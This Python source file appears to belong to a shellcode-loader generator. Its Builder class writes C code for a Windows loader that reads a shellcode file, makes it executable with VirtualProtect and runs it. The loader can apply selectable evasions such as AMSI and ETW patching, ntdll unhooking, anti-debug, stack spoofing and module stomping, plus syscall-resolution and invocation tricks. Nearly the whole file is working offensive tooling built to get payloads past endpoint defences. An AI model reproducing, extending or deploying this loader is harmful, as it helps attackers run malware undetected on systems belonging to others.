from .evasion import _amsi_bypass, _etw_bypass, _unhook_ntdll
from .anti_debug import _anti_debug
from .sleep_encrypt import _sleep_encrypt
from .stack_spoof import _stack_spoof
from .string_encrypt import _string_encrypt
from .module_stomp import _module_stomp
from .hide_threads import _hide_threads
from .ssn_resolution import _ssn_recycled, _ssn_static, _ssn_freshycalls
from .invocation import _invocation_embedded, _invocation_indirect, _invocation_randomized, _invocation_egg, _invocation_callstack


EVASION_MAP = {
    "amsi-bypass": _amsi_bypass,
    "etw-bypass": _etw_bypass,
    "unhook-ntdll": _unhook_ntdll,
    "anti-debug": _anti_debug,
    "sleep-encrypt": _sleep_encrypt,
    "stack-spoof": _stack_spoof,
    "string-encrypt": _string_encrypt,
    "module-stomp": _module_stomp,
    "hide-threads": _hide_threads,
}

SSN_MAP = {
    "static": _ssn_static,
    "recycled": _ssn_recycled,
    "freshycalls": _ssn_freshycalls,
}

INVOCATION_MAP = {
    "embedded": _invocation_embedded,
    "indirect": _invocation_indirect,
    "randomized": _invocation_randomized,
    "egg": _invocation_egg,
    "callstack": _invocation_callstack,
}


class Builder:
    def __init__(self):
        self.evasions = {}
        self.ssn_method = None
        self.invocation_method = None

    def add_evasion(self, name):
        if name not in EVASION_MAP:
            raise ValueError(f"Unknown evasion: {name}")
        self.evasions[name] = EVASION_MAP[name]()

    def set_ssn(self, name):
        if name not in SSN_MAP:
            raise ValueError(f"Unknown SSN method: {name}")
        self.ssn_method = SSN_MAP[name]()

    def set_invocation(self, name):
        if name not in INVOCATION_MAP:
            raise ValueError(f"Unknown invocation method: {name}")
        self.invocation_method = INVOCATION_MAP[name]()

    def _hash(self, name):
        h = 5381
        for c in name:
            h = ((h << 5) + h) + ord(c)
        return h & 0xFFFFFFFF

    def _gen_helpers(self):
        code = []

        code.append("""
static void* _get_ntdll_base(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;
    return *(void**)((unsigned char*)peb + 0x10);
}

static unsigned long _hash_string(const char* str) {
    unsigned long h = 5381;
    int c;
    while ((c = *str++)) h = ((h << 5) + h) + c;
    return h;
}

static void* _resolve_export(void* module, unsigned long hash_target) {
    if (!module) return 0;

    unsigned char* base = (unsigned char*)module;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    printf("[DEBUG] _resolve_export: Looking for hash 0x%08X, found %u exports\\n", hash_target, num_names);

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));
        unsigned long h = _hash_string((const char*)name_addr);

        if (i < 10) {
            printf("[DEBUG] Export %u: %s (hash 0x%08X)\\n", i, (const char*)name_addr, h);
        }

        if (h == hash_target) {
            printf("[DEBUG] Match found: %s\\n", (const char*)name_addr);
            unsigned short ord = ords_ptr[i];
            return (void*)(base + *(unsigned int*)(funcs_ptr + (ord * 4)));
        }
    }

    printf("[DEBUG] No match found for hash 0x%08X\\n", hash_target);
    return 0;
}
""")

        for tech in self.evasions.values():
            if hasattr(tech, 'gen_helpers'):
                code.append(tech.gen_helpers())

        return "\n".join(code)

    def gen_header(self):
        decls = ["#pragma once", "#include <windows.h>", "#include <stdlib.h>", "#include <string.h>", ""]

        for tech in self.evasions.values():
            h = tech.gen_header()
            if h:
                decls.append(h)

        if self.ssn_method:
            h = self.ssn_method.gen_header()
            if h:
                decls.append(h)

        if self.invocation_method:
            h = self.invocation_method.gen_header()
            if h:
                decls.append(h)

        return "\n".join(decls)

    def gen_source(self, header_name=None):
        if header_name:
            code = [f'#include "{header_name}.h"', "#include <windows.h>", "#include <stdlib.h>", "#include <string.h>", "#include <stdio.h>", "#include <intrin.h>", ""]
        else:
            code = ["#include <windows.h>", "#include <stdlib.h>", "#include <string.h>", "#include <stdio.h>", "#include <intrin.h>", ""]

        code.append(self._gen_helpers())

        for tech in self.evasions.values():
            hashes = {}
            if tech.name == "amsi-bypass":
                hashes["AmsiScanBuffer"] = self._hash("AmsiScanBuffer")
                hashes["NtFlushInstructionCache"] = self._hash("NtFlushInstructionCache")
            elif tech.name == "etw-bypass":
                hashes["EtwEventWrite"] = self._hash("EtwEventWrite")
                hashes["NtFlushInstructionCache"] = self._hash("NtFlushInstructionCache")

            if hasattr(tech, 'gen_code'):
                if tech.name == "amsi-bypass":
                    code.append(tech.gen_code(hashes.get("AmsiScanBuffer", 0)))
                elif tech.name == "etw-bypass":
                    code.append(tech.gen_code(hashes.get("EtwEventWrite", 0)))
                elif tech.name == "unhook-ntdll":
                    code.append(tech.gen_code(
                        self._hash("NtOpenSection"),
                        self._hash("NtMapViewOfSection"),
                        self._hash("NtUnmapViewOfSection"),
                        self._hash("NtClose")
                    ))
                elif tech.name == "anti-debug":
                    code.append(tech.gen_code())
                elif tech.name == "sleep-encrypt":
                    code.append(tech.gen_code())
                elif tech.name == "stack-spoof":
                    code.append(tech.gen_code())
                elif tech.name == "string-encrypt":
                    code.append(tech.gen_code())
                elif tech.name == "module-stomp":
                    code.append(tech.gen_code())
                elif tech.name == "hide-threads":
                    code.append(tech.gen_code())
                else:
                    code.append(tech.gen_code())

        if self.ssn_method and hasattr(self.ssn_method, 'gen_code'):
            code.append(self.ssn_method.gen_code())

        if self.invocation_method and hasattr(self.invocation_method, 'gen_code'):
            code.append(self.invocation_method.gen_code())

        code.append(self._gen_main())

        return "\n".join(code)

    def _gen_main(self):
        code = """
int main(int argc, char* argv[]) {
    if (argc < 2) {
        printf("[ERROR] Usage: loader.exe <shellcode.bin>\\n");
        return 1;
    }

    FILE* fp = fopen(argv[1], "rb");
    if (!fp) {
        printf("[ERROR] Cannot open shellcode file: %s\\n", argv[1]);
        return 1;
    }

    fseek(fp, 0, SEEK_END);
    unsigned long payload_size = ftell(fp);
    fseek(fp, 0, SEEK_SET);

    unsigned char* payload = (unsigned char*)malloc(payload_size);
    if (!payload) {
        printf("[ERROR] Memory allocation failed\\n");
        fclose(fp);
        return 1;
    }

    if (fread(payload, 1, payload_size, fp) != payload_size) {
        printf("[ERROR] Failed to read shellcode\\n");
        free(payload);
        fclose(fp);
        return 1;
    }

    fclose(fp);

    printf("[INFO] Loaded shellcode: %lu bytes\\n", payload_size);
"""

        if "amsi-bypass" in self.evasions:
            code += """
    printf("[INFO] Applying AMSI bypass...\\n");
    if (!_patch_amsi()) {
        printf("[ERROR] AMSI bypass failed\\n");
        free(payload);
        return 1;
    }
"""

        if "etw-bypass" in self.evasions:
            code += """
    printf("[INFO] Applying ETW bypass...\\n");
    if (!_patch_etw()) {
        printf("[ERROR] ETW bypass failed\\n");
        free(payload);
        return 1;
    }
"""

        if "anti-debug" in self.evasions:
            code += """
    printf("[INFO] Applying anti-debug...\\n");
    if (!_check_debug()) {
        printf("[WARNING] Debugger detected, continuing anyway\\n");
    }
"""

        code += """
    DWORD old_protect = 0;
    if (!VirtualProtect(payload, payload_size, PAGE_EXECUTE_READWRITE, &old_protect)) {
        printf("[ERROR] VirtualProtect failed\\n");
        free(payload);
        return 1;
    }

    printf("[INFO] Executing shellcode...\\n");
    ((void (*)())payload)();

    printf("[INFO] Shellcode returned\\n");
"""

        if "amsi-bypass" in self.evasions:
            code += """
    _cleanup_amsi();
"""

        code += """
    VirtualProtect(payload, payload_size, old_protect, &old_protect);
    free(payload);
    return 0;
}
"""
        return code
